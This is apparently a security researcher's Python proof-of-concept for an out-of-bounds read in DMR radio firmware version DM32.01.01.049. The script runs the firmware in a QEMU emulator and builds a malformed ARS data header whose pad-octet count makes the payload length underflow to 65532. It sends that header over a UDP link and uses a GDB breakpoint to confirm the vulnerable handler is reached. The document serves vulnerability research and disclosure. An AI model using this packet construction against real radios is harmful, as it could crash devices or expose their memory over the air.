#!/usr/bin/env python3
"""
F1 (ARS OOB read) OTA reachability — DM32.01.01.049, QEMU RX shim.

SAP=1 (ARS), padOctets=10, 1 block -> effective_len = 10-4-10 = -4 -> uint16 65532.
Pre-patch dmrDataDecodeARS() reads payload[0..1] without checking length first.
GDB bp at dmr.block confirms the TSDK block handler is reached (OOB path reachable).

Usage: python3 poc_ars_oob_qemu.py
"""
import os, socket, struct, sys, time
from pathlib import Path

ROOT    = Path('/Users/kfinisterre/Desktop/PromiscRadioFoundary')
UWUROOT = Path('/Users/kfinisterre/Downloads/BaofengPromiscUwU')
sys.path.insert(0, str(ROOT / 'tools'))
sys.path.insert(0, str(ROOT / 'lib'))
sys.path.insert(0, str(UWUROOT / 'tools'))

os.environ.setdefault('QEMU_BINARY',
    str(UWUROOT / 'build/emulator/qemu/build/qemu-system-cskyv2'))
os.environ.setdefault('QEMU_BIOS',
    str(UWUROOT / 'build/emulator/qemu/pc-bios'))

from qemu_runtime import machine, freeport
from gdb_rsp import read_pc
from dbg2_client import Dbg
from test_hardware_stock_matrix import ReliableLink
import dmr_fec as C
from dmr_packets import make_confirmed_block

LABEL    = 'DM32.01.01.049-03107b6f600e'
IMAGE    = ROOT / ('build/release/debug-receivers/' + LABEL + '/qemu/QEMU_ONLY_receiver.bin')
CODEPLUG = UWUROOT / 'build/release/standalone/fixtures/QEMU_ONLY_bench-codeplug.bin'

DMR_BLOCK   = 0x0302542c   # TSDK confirmed-block handler in .049 flash
DMR_COUNTER = 0x0003c5e0   # B4 counter

DST_ID = 123
SRC_ID = 1
FREQ   = 145_525_000


def _crc16(data):
    return C.crc16_ccitt(data, init=0x0000, mask=0x3333)


def _build_header(nblocks, dst, src, sap, pad_octets):
    h = bytearray(10)
    h[0] = (1 << 7) | (1 << 6) | 0b0011
    h[1] = (sap & 0xF) << 4
    h[2:5] = dst.to_bytes(3, 'big')
    h[5:8] = src.to_bytes(3, 'big')
    h[8] = (1 << 7) | (nblocks & 0x7F)
    h[9] = pad_octets & 0x1F
    crc = _crc16(bytes(h))
    return bytes(h) + bytes([(crc >> 8) & 0xFF, crc & 0xFF])


def _dmr2(ftype, payload):
    return (b'DMR2' + struct.pack('>I', FREQ)
            + bytes([1, 0, ftype, len(payload)]) + payload.ljust(24, b'\x00'))


def main():
    if not IMAGE.exists():
        sys.exit('Image not found: ' + str(IMAGE))

    # SAP=1 (ARS), padOctets=10, 1 block -> effective_len = 10-4-10 = -4 -> uint16 65532
    PAD_OCTETS = 10
    hdr = _build_header(nblocks=1, dst=DST_ID, src=SRC_ID, sap=1, pad_octets=PAD_OCTETS)
    hdr_frame = _dmr2(6, hdr)
    blk_frame = _dmr2(7, make_confirmed_block(b'\x00' * 10, dbsn=0))

    expect = (10 - 4 - PAD_OCTETS) & 0xffff
    print('[F1-ARS] SAP=1 padOctets=' + str(PAD_OCTETS) + ' -> DM32.01.01.049 via QEMU RF link')
    print('  h[9]=0x' + format(hdr[9],'02x') + ' padOctets=' + str(hdr[9]&31) + ', bp=0x' + format(DMR_BLOCK,'x'))
    print('  effective_len = uint16(10-4-' + str(PAD_OCTETS) + ') = ' + str(expect))
    print()

    dmr_port = freeport()
    with machine(IMAGE, Path('/tmp/poc_ars_oob.log'), extra_env={
        'DM32_ADC_CH2': '0x2e0', 'DM32_SPINOR': str(CODEPLUG),
        'DM32_DMR_LINK_BIND': dmr_port, 'DM32_DMR_LINK_PEER': freeport(),
    }) as (c, serial):
        c.command('Z0,' + format(DMR_BLOCK,'x') + ',2')
        c.send_packet('c')
        time.sleep(3)

        dbg = Dbg(ReliableLink('socket://127.0.0.1:' + str(serial), timeout=3, retries=2), chunk=32)
        ctr_before = dbg.readw(DMR_COUNTER, 1)[0]
        print('  counter before : 0x' + format(ctr_before,'08x'))

        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.sendto(hdr_frame, ('127.0.0.1', dmr_port))
            time.sleep(0.05)
            s.sendto(blk_frame, ('127.0.0.1', dmr_port))

        c.sock.settimeout(5.0)
        bp_fired = False
        actual_pc = 0
        try:
            stop_reply = c.read_packet()
            pc_method = read_pc(c)
            actual_pc = pc_method[0] if isinstance(pc_method, tuple) else pc_method
            bp_fired = True
            print('  GDB stop: ' + repr(stop_reply) + '  PC=0x' + format(actual_pc,'08x'))
            c.command('z0,' + format(DMR_BLOCK,'x') + ',2')
            c.send_packet('c')
            c.sock.settimeout(20.0)
        except Exception as e:
            print('  GDB: no stop within 5s (' + str(e) + ')')
            c.sock.settimeout(20.0)
        time.sleep(0.3)

        try:
            ctr_after = dbg.readw(DMR_COUNTER, 1)[0]
        except Exception as e:
            print('  DBG2 read failed: ' + str(e))
            ctr_after = 0
        print('  counter after  : 0x' + format(ctr_after,'08x'))
        print()

        if bp_fired:
            print('PASS -- dmr.block bp fired: ARS OOB path reachable OTA in .049')
            return 0
        else:
            print('FAIL -- dmr.block bp never fired (frame rejected)')
            return 1

if __name__ == '__main__':
    sys.exit(main())
